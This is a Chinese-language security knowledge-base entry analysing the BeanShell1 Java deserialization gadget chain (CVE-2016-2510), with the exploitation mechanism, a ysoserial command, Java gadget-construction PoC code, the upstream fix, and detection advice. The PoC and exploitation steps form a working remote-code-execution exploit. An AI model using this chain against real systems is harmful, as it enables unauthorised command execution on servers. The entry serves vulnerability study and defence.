---
id: web-java-deser-beanshell1-priorityqueue-proxy-xthis-rce
title: BeanShell1 反序列化链（CVE-2016-2510）：PriorityQueue 触发动态代理 Comparator，XThis invocationHandler 转发到 Interpreter 的 compare 方法执行命令
type: scenario
domain: web
path: web/java/deserialization
technique: beanshell1-priorityqueue-dynamic-proxy-xthis-rce
tags:
- java
- deserialization
- beanshell
- ysoserial
- gadget-chain
- priorityqueue
- dynamic-proxy
- rce
cve:
- CVE-2016-2510
severity: critical
confidence: high
status: verified
created: '2026-12-14'
updated: '2026-12-14'
verification:
  verified_by: V1234
  verified_at: '2026-12-14T08:37:31+08:00'
  notes: 已对照原文全文与全部9张图片核对：bsh 2.0b5 依赖、ysoserial BeanShell1 生成与弹计算器、getObject 源码、Handler.invoke 到 invokeImpl 再到 invokeMethod 的调用栈、PriorityQueue.readObject 经 heapify 与 siftDownUsingComparator 触发代理 compare、修复提交给 invocationHandler 加 transient 均与原文一致；原文未明确受影响版本区间，未设 affected_versions；无未验证点
url: /docs/web/java/deserialization/web-java-deser-beanshell1-priorityqueue-proxy-xthis-rce/
draft: false
kb_aliases:
- BeanShell1
- ysoserial BeanShell
- CVE-2016-2510
- PriorityQueue 动态代理 Comparator
- XThis invocationHandler
- BeanShell 反序列化
---

## 一句话结论

BeanShell 的 `XThis` 把 `invocationHandler` 作为普通字段参与序列化；ysoserial 的 BeanShell1 先把命令封装成 BeanShell 解释器中的 `compare` 方法，再用该 handler 生成 `Comparator` 动态代理并放进 `PriorityQueue`。反序列化时 `PriorityQueue.readObject → heapify → siftDownUsingComparator → comparator.compare` 触发代理 `invoke`，经 `invokeImpl`/`invokeMethod` 调到脚本方法，`ProcessBuilder` 启动命令，形成反序列化 RCE（CVE-2016-2510）。

## 原理

- **BeanShell 可动态定义方法**：BeanShell 是能在 JVM 中按 Java 语法执行脚本的解释器，`Interpreter.eval("compare(Object foo, Object bar){ ... }")` 会把方法定义进其 namespace。
- **payload 方法体**：ysoserial 把命令按空格拆分并转义引号，拼成 `new java.lang.ProcessBuilder(new String[]{"cmd","arg"}).start(); return new Integer(1);`，包在 `compare(Object foo, Object bar)` 方法里交给 `Interpreter.eval`。
- **XThis 与 handler**：`new XThis(i.getNameSpace(), i)` 的父类 `This` 持有 `invocationHandler` 字段（默认 `new Handler()`）。`Handler` 实现 `InvocationHandler`，`invoke()` 转 `invokeImpl()`；`invokeImpl` 对不是 `toString/hashCode/equals` 的方法名调用 `XThis.invokeMethod`，在 namespace 中按方法名查找脚本方法并执行。
- **动态代理 + PriorityQueue 触发**：反射取出 `xt.invocationHandler`，`Proxy.newProxyInstance(..., Comparator.class, handler)` 生成 `Comparator` 代理；`new PriorityQueue(2, comparator)` 并用反射把 `queue` 设为 `{1,1}`、`size` 设为 2。
- **反序列化路径**：`PriorityQueue.readObject` 读入 size 与元素后调用 `heapify()`；`siftDownUsingComparator` 调用 `comparator.compare(x, c)`——由于 comparator 是动态代理，进入 `Handler.invoke → invokeImpl → invokeMethod`，按 `compare` 找到并执行脚本方法，`ProcessBuilder.start()` 执行命令。
- **为什么成立**：重建堆必然调用 comparator；攻击者控制 comparator 为动态代理，而代理的 handler 可序列化且能把调用转发到 BeanShell 解释器里的同名脚本方法。整条链只用 JDK 类与 bsh，不依赖目标业务代码。
- **修复**：BeanShell 提交 `1ccc66bb` 给 `XThis.invocationHandler` 加上 `transient`，序列化不再携带 handler，反序列化后的代理没有转发目标，链断开。

## 触发条件

- 目标 classpath 含未修复的 bsh（原文测试使用 2.0b5；修复后 handler 为 transient）。
- 存在对不可信数据调用 `ObjectInputStream.readObject` 的入口（RMI、MQ、session、自定义协议等）。
- 未部署 JEP 290 `ObjectInputFilter` 等类白名单，序列化流可携带 `PriorityQueue`、动态代理与 bsh 类。

## 利用步骤

1. 用 ysoserial 生成 payload：`java -jar ysoserial.jar BeanShell1 "command" > payload.bin`（或按下面 gadget 代码自写）。
2. 把序列化字节通过目标反序列化入口提交（HTTP 参数、Cookie、RMI、MQ 消息等）。
3. 命令在服务端执行；无回显时用外带（DNS/HTTP 请求）或反弹 shell 确认。

## PoC

```bash
java -jar ysoserial-master-55f1e7c35c-1.jar BeanShell1 "open /System/Applications/Calculator.app" > test.txt
```

gadget 构造核心（ysoserial BeanShell1 逻辑，简化）：

```java
String payload = "compare(Object foo, Object bar) {new java.lang.ProcessBuilder(new String[]{\"id\"}).start();return new Integer(1);}";
Interpreter i = new Interpreter();
i.eval(payload);

XThis xt = new XThis(i.getNameSpace(), i);
InvocationHandler handler = (InvocationHandler) Reflections.getField(xt.getClass(), "invocationHandler").get(xt);

Comparator comparator = (Comparator) Proxy.newProxyInstance(
        Comparator.class.getClassLoader(), new Class<?>[]{Comparator.class}, handler);

PriorityQueue<Object> priorityQueue = new PriorityQueue<>(2, comparator);
Reflections.setFieldValue(priorityQueue, "queue", new Object[]{1, 1});
Reflections.setFieldValue(priorityQueue, "size", 2);
// 序列化 priorityQueue，在目标 readObject 时触发 comparator.compare -> ProcessBuilder
```

说明：原文为 ysoserial 源码分析并演示弹计算器，PoC 未在本机复跑；命令数组按目标系统调整。

## 变体与关联

- 同一 PriorityQueue 触发面在 Spring AOP 系列 gadget 中也使用（`web-java-deser-spring-aop-aspectjaroundadvice-priorityqueue-jndi`、`web-java-deser-spring-aop-methodbeforeadvice-priorityqueue-arbitrary-method`），区别是 comparator 来源为 Spring Advice 而非动态代理 + BeanShell。
- BeanShell 的 Web 直接入口：Tomcat InvokerServlet + `bsh.servlet.BshServlet`（`web-java-component-tomcat-invoker-servlet-bshservlet-beanshell-rce`）；Landray EKP 的 sbean BeanShell（`web-java-component-landray-ekp-dataxml-sbean-beanshell-rce`）。
- 关联：其他 JDK 动态代理 gadget（CC1 LazyMap proxy、`web-java-deser-resolveproxyclass-blacklist-hutool-mapproxy` 等）。
- 边界：bsh 已修复（handler transient）、ObjectInputFilter/类白名单拦截 PriorityQueue/Proxy/bsh 类、入口不使用 Java 原生反序列化时失效。

## 检测与防御

- 升级 BeanShell 到修复版本；避免用 `ObjectInputStream` 处理不可信数据，改用 JSON 等安全格式。
- 部署 JEP 290 `ObjectInputFilter` 类白名单，拒绝 `java.util.PriorityQueue`、`com.sun.proxy.*`、`bsh.*` 等组合。
- 检测：序列化流中出现 `PriorityQueue` + 动态代理 + `bsh.XThis`/`bsh.This` 类名；反序列化后出现 `ProcessBuilder` 子进程；RMI/MQ 来源的异常 `readObject`。
- 运行时可用 RASP/Java agent 监控 `readObject` 与 `ProcessBuilder.start`，并对反序列化异常告警。
